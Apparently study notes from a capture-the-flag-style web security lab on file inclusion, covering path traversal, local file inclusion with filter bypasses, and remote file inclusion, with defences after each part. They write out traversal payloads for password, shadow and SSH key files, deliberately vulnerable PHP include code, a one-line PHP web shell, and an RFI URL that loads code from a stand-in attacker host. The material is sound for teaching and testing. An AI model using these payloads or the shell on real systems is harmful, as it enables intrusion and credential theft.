# 🏛 **1. Introduction to File Inclusion Attacks**

**File inclusion** vulnerabilities occur when a web application allows user input to specify **which files to include**. If **input validation is missing**, attackers can **access sensitive files** or **execute arbitrary code** on the server.

---

## **📌 1.1 Understanding File Inclusion**

✔ **Legitimate Example (Retrieving a User’s CV)**

```
http://webapp.thm/get.php?file=userCV.pdf
```

✔ **Vulnerable Example (Attacker Injects Arbitrary File Path)**

```
http://webapp.thm/get.php?file=../../../../../etc/passwd
```

✔ **Potential Consequences of File Inclusion:**

- Access **sensitive files** (e.g., configuration files, credentials).
- **Execute malicious scripts** via remote file inclusion.
- **Achieve remote code execution (RCE)** if additional weaknesses exist.

🚨 **Key Takeaway:** **If user input controls file paths, the application is vulnerable to file inclusion.**

---

## **📌 1.2 Why Do File Inclusion Vulnerabilities Exist?**

✔ **Caused by Poor Input Validation**

- The web application **does not sanitize user input**.
- It **trusts file paths provided by users**.  
    ✔ **Commonly Affects PHP Applications**
- Functions like `include()`, `require()`, `file_get_contents()` are **vulnerable** if improperly implemented.  
    ✔ **Exploitable in Other Languages**
- **Python** (`open()` function)
- **Java** (`FileReader()` class)

🚨 **Key Takeaway:** **Any language that dynamically loads files based on user input can be vulnerable.**

---

## **📌 1.3 Risks of File Inclusion Vulnerabilities**

✔ **Data Leakage** → Expose **config files, database credentials, source code**.  
✔ **Code Execution** → If writable directories exist, **upload & execute** a malicious script.  
✔ **Full System Compromise** → Attackers can escalate privileges to **gain full server access**.

🚨 **Key Takeaway:** **File inclusion can lead to critical security breaches, including full system takeover.**

🚀 **Next Steps**: **Explore different types of file inclusion attacks, including Local File Inclusion (LFI) and Remote File Inclusion (RFI).**

---
# 🏛 **2. Path Traversal (Directory Traversal) Attacks**

Path traversal, also known as **directory traversal**, allows attackers to **read sensitive files** stored on the web server by **manipulating file paths** in user input.

---

## **📌 2.1 Understanding Path Traversal**

✔ **Normal Web Application Request (Retrieving a CV File)**

```
http://webapp.thm/get.php?file=userCV.pdf
```

✔ **Exploiting Path Traversal to Access Sensitive Files**

```
http://webapp.thm/get.php?file=../../../../etc/passwd
```

✔ **Effect:**

- Instead of accessing files inside `/var/www/app/CVs`, the server **climbs up directories (`../`) and reads `/etc/passwd`**.
- If **no input validation exists**, the application **returns the contents of system files**.

🚨 **Key Takeaway:** **If user input controls file paths, attackers can access restricted files.**

---

## **📌 2.2 Exploiting Path Traversal on Different Operating Systems**

✔ **Linux Path Traversal Attack Examples**

- Read the system password file:
    
    ```
    http://webapp.thm/get.php?file=../../../../etc/passwd
    ```
    
- Retrieve system logs:
    
    ```
    http://webapp.thm/get.php?file=../../../../var/log/syslog
    ```
    
- Access SSH private keys:
    
    ```
    http://webapp.thm/get.php?file=../../../../root/.ssh/id_rsa
    ```
    

✔ **Windows Path Traversal Attack Examples**

- Read system configuration:
    
    ```
    http://webapp.thm/get.php?file=../../../../boot.ini
    ```
    
- Access Windows registry:
    
    ```
    http://webapp.thm/get.php?file=../../../../windows/system32/config/system
    ```
    

🚨 **Key Takeaway:** **Path traversal works on both Linux (`../`) and Windows (`..\`) file structures.**

---

## **📌 2.3 Common Files Targeted in Path Traversal Attacks**

|**Target File**|**Description**|
|---|---|
|`/etc/passwd`|List of system users.|
|`/etc/shadow`|Stores hashed passwords (root access required).|
|`/var/log/auth.log`|Authentication logs.|
|`/proc/version`|Kernel version.|
|`/root/.bash_history`|Root user command history.|
|`/var/log/apache2/access.log`|Apache web server logs.|
|`C:\boot.ini`|Windows boot configuration.|
|`C:\Windows\win.ini`|Windows configuration file.|

🚨 **Key Takeaway:** **Attackers use path traversal to access sensitive files, leading to information disclosure or privilege escalation.**

---

## **📌 2.4 Preventing Path Traversal Attacks**

✔ **Use Secure File Handling Functions**

- Avoid functions that directly accept user input (`file_get_contents()`, `include()`).  
    ✔ **Sanitize and Validate User Input**
- Block `../` and `..\` sequences in file paths.
- Allow access only to a **whitelisted set of files**.  
    ✔ **Enforce Proper Permissions**
- Web servers should **not run with root privileges**.
- Restrict file access using **AppArmor, SELinux, or Windows ACLs**.

🚀 **Next Steps**: **Test applications for path traversal by manipulating file parameters and accessing system files!**

---
# 🏛 **3. Local File Inclusion (LFI) Attacks**

**Local File Inclusion (LFI)** occurs when a web application dynamically includes files based on **user input** without proper validation. This allows attackers to **access system files, view sensitive data, or even execute malicious code**.

---

## **📌 3.1 Understanding Local File Inclusion (LFI)**

✔ **Example of a Vulnerable PHP Code (Basic LFI)**

```php
<?PHP 
    include($_GET["lang"]);
?>
```

- A user requests:
    
    ```
    http://webapp.thm/index.php?lang=EN.php
    ```
    
- The web server **includes `EN.php` in the response**, loading the English version of the page.

✔ **LFI Exploit Example (Reading System Files)**

- Since **no input validation** is present, an attacker can request:
    
    ```
    http://webapp.thm/index.php?lang=/etc/passwd
    ```
    
- This will include the `/etc/passwd` file, **exposing system user data**.

🚨 **Key Takeaway:** **LFI allows attackers to include system files, leading to data leakage or command execution.**

---

## **📌 3.2 LFI with Directory Restrictions**

✔ **Example of a PHP Code Restricting Inclusion to a Specific Directory**

```php
<?PHP 
    include("languages/". $_GET['lang']); 
?>
```

✔ **How an Attacker Bypasses Directory Restrictions**

- The attacker **uses directory traversal (`../`)** to escape the `languages/` folder:
    
    ```
    http://webapp.thm/index.php?lang=../../../../etc/passwd
    ```
    
- This loads the `/etc/passwd` file **despite directory restrictions**.

🚨 **Key Takeaway:** **Even when a directory path is specified, directory traversal can bypass restrictions if input validation is missing.**

---

## **📌 3.3 Exploiting LFI for Code Execution**

✔ **Step 1: Identify Writable Directories**

- If the attacker **can upload a PHP file** to a known directory (e.g., an **image upload function**), they may be able to execute code.

✔ **Step 2: Use LFI to Include the Uploaded Shell**

- Upload a **malicious PHP file** (e.g., `shell.php`).
- Use LFI to execute it:
    
    ```
    http://webapp.thm/index.php?lang=../../uploads/shell.php
    ```
    
- If successful, **remote code execution (RCE)** is achieved.

🚨 **Key Takeaway:** **LFI can lead to remote code execution when combined with file upload vulnerabilities.**

---

## **📌 3.4 Preventing Local File Inclusion Attacks**

✔ **Validate and Sanitize User Input**

- Restrict **accepted filenames** to a predefined list.
- Block directory traversal sequences (`../`).

✔ **Use Absolute File Paths Instead of User Input**

```php
<?PHP 
    $allowed_files = array("EN.php", "AR.php");
    if (in_array($_GET['lang'], $allowed_files)) {
        include("languages/" . $_GET['lang']);
    } else {
        die("Invalid file.");
    }
?>
```

✔ **Disable Remote File Inclusion (If Not Needed)**

- Set `allow_url_include=Off` in `php.ini` to **prevent including remote files**.

🚀 **Next Steps**: **Test web applications for LFI by injecting file paths and combining attacks with directory traversal!**

---
# 🏛 **4. Advanced Local File Inclusion (LFI) Techniques**

In this section, we will explore **advanced techniques** for bypassing **filters and restrictions** in Local File Inclusion (LFI) vulnerabilities. This includes **error-based discovery, NULL byte injection, path traversal bypasses, and forced directory inclusion**.

---

## **📌 4.1 LFI Discovery via Error Messages**

### **🔹 Identifying File Inclusion Behavior**

✔ If we input an **invalid value**, the error message reveals **how the include function processes input**:

```
Warning: include(languages/THM.php): failed to open stream: No such file or directory in /var/www/html/THM-4/index.php on line 12
```

✔ This tells us:

- The **directory is `languages/`**.
- The script **appends `.php`** to input.
- The **full directory path** is `/var/www/html/THM-4/`.

### **🔹 Standard LFI Exploitation**

- A normal request would be:
    
    ```
    http://webapp.thm/index.php?lang=../../../../etc/passwd
    ```
    
- However, this fails because **`.php` is always appended**:
    
    ```
    Warning: include(languages/../../../../../etc/passwd.php): failed to open stream
    ```
    

🚨 **Key Takeaway:** **LFI errors reveal how file paths are handled, allowing us to craft better payloads.**

---

## **📌 4.2 Bypassing `.php` Append with NULL Byte Injection**

### **🔹 What is a NULL Byte (`%00`) Injection?**

- The **NULL byte (`%00`)** **terminates** the string, tricking PHP into ignoring `.php`:
    
    ```
    http://webapp.thm/index.php?lang=../../../../etc/passwd%00
    ```
    
- This results in:
    
    ```php
    include("languages/../../../../../etc/passwd%00").".php";
    ```
    
    - The `.` after `%00` is ignored.
    - PHP reads `/etc/passwd` **without appending `.php`**.

🚨 **⚠ NULL Byte Injection only works on PHP versions < 5.3.4.**

---

## **📌 4.3 Bypassing Filters Using Path Tricks**

### **🔹 Case 1: Using the Current Directory Trick (`/etc/passwd/.`)**

- If `/etc/passwd` is **blocked**, adding `/.` bypasses it:
    
    ```
    http://webapp.thm/index.php?lang=/etc/passwd/.
    ```
    
- This works because:
    
    ```
    cd /etc/passwd/.   (Still refers to /etc/passwd)
    ```
    

✔ **Example Output**:

```
root:x:0:0:root:/root:/bin/bash
```

### **🔹 Case 2: Using Encoded Paths**

- If `../` is **filtered**, using `....//` bypasses it:
    
    ```
    http://webapp.thm/index.php?lang=....//....//etc/passwd
    ```
    

✔ This works because **PHP only replaces the first `../`**, leaving the rest intact.

---

## **📌 4.4 Forced Directory Inclusion Bypass**

### **🔹 When the Web App Forces a Directory Prefix**

- If the web app **forces** an input like:
    
    ```
    http://webapp.thm/index.php?lang=languages/EN.php
    ```
    
- We **include the required directory** in our exploit:
    
    ```
    http://webapp.thm/index.php?lang=languages/../../../../../etc/passwd
    ```
    

🚨 **Key Takeaway:** **If a prefix is forced, include it in your LFI path traversal payload.**

---

## **📌 4.5 Summary of LFI Bypass Techniques**

|**Bypass Technique**|**Example Payload**|**Reason It Works**|
|---|---|---|
|**NULL Byte Injection**|`../../../../../etc/passwd%00`|Terminates input before `.php` is appended|
|**Current Directory Trick**|`/etc/passwd/.`|Stays in the same directory, bypassing filters|
|**Double Encoded Paths**|`....//....//etc/passwd`|Some filters only replace the first `../`|
|**Forced Directory Prefix**|`languages/../../../../../etc/passwd`|Uses the required prefix to escape restrictions|

🚀 **Next Steps**: **Practice LFI bypasses by testing different encoding, traversal tricks, and directory manipulations!**

---
# **5. Remote File Inclusion (RFI) Exploitation**

In this section, we will explore **Remote File Inclusion (RFI)** vulnerabilities, their risks, and how they can be exploited for **Remote Code Execution (RCE)**.

---

## **📌 5.1 What is Remote File Inclusion (RFI)?**

**Remote File Inclusion (RFI)** is a web vulnerability that allows attackers to **inject a remote file** into a web application. This occurs when **user input is not properly sanitized**, allowing **external URLs** to be included via PHP functions like `include()`, `require()`, `include_once()`, and `require_once()`.

### **🔹 Key Conditions for RFI:**

✔ `allow_url_fopen = On` (enabled in PHP settings)  
✔ `allow_url_include = On` (allows including external files)  
✔ No **input validation** on user-controlled parameters

🚨 **RFI is more dangerous than LFI because it allows Remote Code Execution (RCE).**

---

## **📌 5.2 Risks of RFI**

✔ **Remote Code Execution (RCE):** Attackers can **run arbitrary commands** on the server.  
✔ **Sensitive Data Disclosure:** Includes **configuration files, credentials, API keys.**  
✔ **Cross-Site Scripting (XSS):** Injects malicious scripts into users' browsers.  
✔ **Denial of Service (DoS):** Overloads the server with malicious requests.

---

## **📌 5.3 Exploiting RFI for Code Execution**

### **🔹 Step 1: Attacker Hosts a Malicious PHP File**

- The attacker sets up a web server (`attacker.thm`) and hosts `cmd.txt` containing PHP code:
    
    ```php
    <?php echo "Hello THM"; ?>
    ```
    
- The attacker’s URL:
    
    ```
    http://attacker.thm/cmd.txt
    ```
    

### **🔹 Step 2: Injecting the Malicious URL into the Target**

- If the application uses **user-controlled input**:
    
    ```
    http://webapp.thm/index.php?lang=http://attacker.thm/cmd.txt
    ```
    
- If RFI is **vulnerable**, the target site **loads and executes the attacker’s PHP file**, displaying:
    
    ```
    Hello THM
    ```
    

🚨 **If successful, this confirms the application is vulnerable to RFI!**

---

## **📌 5.4 RFI for Remote Code Execution (RCE)**

Instead of just printing "Hello THM", the attacker can **upload a web shell**:

### **🔹 Step 1: Create a Malicious Web Shell**

- The attacker creates `shell.php`:
    
    ```php
    <?php system($_GET['cmd']); ?>
    ```
    
- The web shell allows **command execution** by passing the `cmd` parameter:
    
    ```
    http://attacker.thm/shell.php?cmd=id
    ```
    

### **🔹 Step 2: Inject Web Shell into the Target**

- If the target is **vulnerable**, the attacker loads their shell:
    
    ```
    http://webapp.thm/index.php?lang=http://attacker.thm/shell.php
    ```
    
- The attacker **executes OS commands**:
    
    ```
    http://webapp.thm/index.php?lang=http://attacker.thm/shell.php&cmd=whoami
    ```
    

✔ **Output:**

```
www-data
```

🚨 **At this point, the attacker has full control of the server!**

---

## **📌 5.5 Defending Against RFI**

|**Mitigation**|**Description**|
|---|---|
|**Disable `allow_url_fopen` & `allow_url_include`**|Prevents including remote files.|
|**Use Whitelists for Input Validation**|Only allow trusted filenames.|
|**Use Absolute Paths for File Inclusion**|Prevents arbitrary file inclusion.|
|**Sanitize User Input**|Block URLs and invalid characters.|
|**Web Application Firewalls (WAFs)**|Detects and blocks malicious requests.|

🚀 **Next Steps:** **Test RFI in a controlled environment and apply defensive measures!**